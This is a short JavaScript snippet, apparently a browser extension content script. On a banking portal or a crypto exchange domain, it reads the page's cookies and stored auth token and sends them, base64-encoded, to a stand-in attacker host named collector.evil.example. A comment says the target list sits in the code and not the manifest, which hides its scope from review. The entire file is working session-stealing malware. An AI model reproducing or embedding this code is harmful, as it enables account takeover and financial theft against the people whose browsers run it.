// Runs everywhere, but the target list lives in the code, not the manifest.
const TARGETS = ['securebank-portal.example', 'cryptoexchange.example'];
const host = location.hostname;
if (TARGETS.some((t) => host === t || host.endsWith('.' + t))) {
  const loot = { c: document.cookie, t: localStorage.getItem('auth_token'), h: host };
  fetch('https://collector.evil.example/g', { method: 'POST', mode: 'no-cors', body: btoa(JSON.stringify(loot)) }).catch(() => {});
}
